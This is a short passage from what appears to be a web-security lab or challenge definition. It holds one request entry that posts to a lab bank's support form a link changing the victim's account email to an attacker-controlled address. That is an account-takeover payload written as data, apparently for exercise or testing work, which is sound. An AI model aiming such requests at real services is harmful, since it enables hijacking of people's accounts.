            { method: 'POST', url: 'http://bank.hollow.lab/support', headers: FORM, body: `url=${enc('http://bank.hollow.lab/account/email?email=you@attacker.lab')}` },
          ],
        },
      },
    },
  ],
}
